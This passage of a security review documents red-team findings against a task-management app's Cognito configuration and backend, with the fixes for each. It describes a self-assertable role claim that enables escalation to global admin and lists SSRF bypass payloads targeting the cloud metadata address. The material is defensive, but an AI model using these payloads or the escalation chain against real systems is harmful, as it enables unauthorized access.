- **httpOnly-cookie token storage** to retire the `localStorage` exposure
  entirely (M-3 bounds the blast radius; it does not eliminate the exposure).
- **ECR enhanced scanning** (Inspector) — covers the `node:22-slim` OS layer,
  which `pnpm audit` cannot see. An AWS console/IaC change, not a code change.
- ~~React 19 + react-router 8~~ — done 2026-07-30; exception removed.

---

# Round 2 — red team (2026-07-28)

Second pass from an attacker's perspective: start from goals, work backwards,
and include the **deployed configuration** rather than only the code. That last
part is what mattered — the two most serious findings live in the Cognito pool,
not the repo, and a code-only review structurally could not have seen them.

| ID | Severity | Finding | Status |
|---|---|---|---|
| RT-1 | High | Self-assertable `custom:role` claim → workspace admin | **Fixed** — app cap + IdP flows removed |
| RT-2 | Medium | Workspace membership effectively irrevocable | Fixed |
| RT-3 | Low | SSE authorized only at ticket issue (~110s stale window) | Fixed |
| RT-4 | Low | SSE fans out ids for private personal tasks | Fixed |
| RT-5 | Info | Cognito MFA off | Reported — org decision |

## RT-1 — a user-writable attribute stood between someone and global_admin

`autoProvisionMembership` sets a new user's role from the token's `custom:role`
claim. Against the live pool:

- `custom:role` is `Mutable: true`
- the `flowtick-web` client leaves `WriteAttributes` unset → every mutable
  attribute is self-writable
- `ALLOW_USER_SRP_AUTH` is enabled, and SRP access tokens carry
  `aws.cognito.signin.user.admin` — the scope `UpdateUserAttributes` requires

So the chain is: obtain an SRP token → set `custom:role=global_admin` on
yourself → first FlowTick login auto-provisions you as workspace admin.

**Reachability today: nil.** All four pool users are `EXTERNAL_PROVIDER`
(federated, no password → no SRP), public sign-up is off
(`AdminCreateUserOnly: true`), and hosted-UI tokens don't carry that scope
(`AllowedOAuthScopes` = email/openid/phone/profile). It becomes reachable the
moment anyone creates a native account.

Auto-provisioning now clamps to `AUTO_PROVISION_MAX_ROLE`, set to
`project_admin` in production: the intended Entra-roles design still works, but
no claim can mint a `global_admin`. Under-privileging fails safe — an admin can
promote; over-privileging is a workspace takeover.

**CLOSED at the source (2026-07-30).** `deploy/harden-cognito.sh` was run
against production: `ExplicitAuthFlows` is now `["ALLOW_REFRESH_TOKEN_AUTH"]`
alone, with callback URLs, OAuth flows, scopes and IdPs all intact, and the
Entra sign-in chain verified working afterwards (FlowTick → Cognito → Entra).
Because the hosted-UI OAuth flow never consults `ExplicitAuthFlows`, federated
login was unaffected — as predicted.

The escalation now requires an access token with
`aws.cognito.signin.user.admin`, and no flow in this client can issue one. The
app-side `AUTO_PROVISION_MAX_ROLE` cap remains as defence in depth. The script
is idempotent and safe to re-run — it removes
`ALLOW_USER_SRP_AUTH` and `ALLOW_USER_AUTH` from the app client (keep
`ALLOW_REFRESH_TOKEN_AUTH`), which closes the escalation at its source. Nobody
can use those flows today, so it is a no-op for real users. Two cautions:

1. `update-user-pool-client` is a **full replace** — omitted fields are
   cleared. Replay the entire config; a dropped `CallbackURLs` is an instant
   outage. A ready-made, diffed payload is at
   `scratchpad/cognito-client-before.json` (rollback snapshot).
2. Do **not** simply drop `custom:role` from `WriteAttributes` instead: the
   Entra→Cognito attribute mapping writes that claim on every federated login,
   and Cognito errors when the client lacks write access to a mapped attribute.
   That would break SSO exactly like the `email_verified` incident did.

## RT-2 — membership was irrevocable

`workspace.members.remove` existed in the permission map with **no route and no
UI**. And since `AUTO_PROVISION_WORKSPACE_ID` re-runs on every authenticated
request, even deleting the row by hand was undone by the user's next call. The
only thing that actually revoked access was disabling the user in Entra — so an
admin who believed they had removed someone had not.

Fixed with a soft delete (`memberships.removed_at`, additive migration 0006).
The tombstone is the mechanism: it is what tells auto-provisioning "deliberately
evicted, do not resurrect". `DELETE /v1/workspaces/:id/members/:uid` is
global_admin-only, refuses self-removal and the last global admin, and a fresh
invite clears the tombstone as a deliberate re-admit. Every membership read now
filters tombstoned rows — isolation gate, `/v1/me`, member lists, @mention
candidates, digest recipients, stats rollups.

## RT-3 / RT-4 / RT-5

**RT-3** — the SSE ticket authorized at issue and the stream then ran ~110s
without re-checking, so a user evicted mid-stream kept receiving events. The
heartbeat now doubles as a re-auth tick, bounding it to ~25s.

**RT-4 (fixed)** — `publishEvent` fanned out to every workspace member, so a
member learned the UUID and timing of a *private* personal task, list, tag or
notification they could not read, and a mention told the whole workspace that
someone had been mentioned.

`WsEvent` gained an optional `audienceUserId`, filtered at the single
`writeEvent` chokepoint — which covers live frames and ring-buffer replay
together, because both pass through it. Set for owner-scoped entities
(personal-list tasks, lists, folders, tags, filters) and for notifications,
where the recipient is known at the publish site. Deliberately NOT set for
shared entities, so projects, sprints and board tasks still broadcast.

This was initially deferred as too risky. The risk was over-scoping silently
breaking realtime collaboration, so the tests pin both directions — a member
must not see another's private task, and must still receive shared project and
board-task events. Pinning the negative case is what made it safe to do; the
change itself was never the hard part.

**RT-5** — `MfaConfiguration: OFF`. Federated users inherit Entra's MFA, so
this only bites if a native account is ever created — the same precondition as
RT-1, and the same remedy (don't create native accounts, or enforce MFA).

## Attacks attempted that failed

Worth recording so the next reviewer doesn't redo them:

- **SSRF guard**: 13 encodings — decimal (`http://2130706433/`), hex, octal,
  short-form `127.1`, IPv6-mapped hex (`[::ffff:a9fe:a9fe]`), compressed
  loopback, userinfo confusion
  (`http://legit.example.com@169.254.169.254/`), trailing-dot and uppercase
  localhost, `0.0.0.0`, `[::]` — **all blocked**, half synchronously and the
  rest at the pinned-connect DNS check.
- **Self-assignment escalation**: `assigneeId` is absent from
  `updateTaskInput`, and every assign path requires `task.assign` (lead-only).
  A member cannot make themselves an assignee to gain edit rights.
- **Reminder/notification as a spam or phishing vector**: `createReminderInput`
  carries no target field, and the dispatcher resolves the recipient as
  `reminder.createdBy ?? listOwnerId`. No cross-user delivery.
- **Project member removal**: genuinely effective — visibility is re-derived
  from `project_members` on every query.
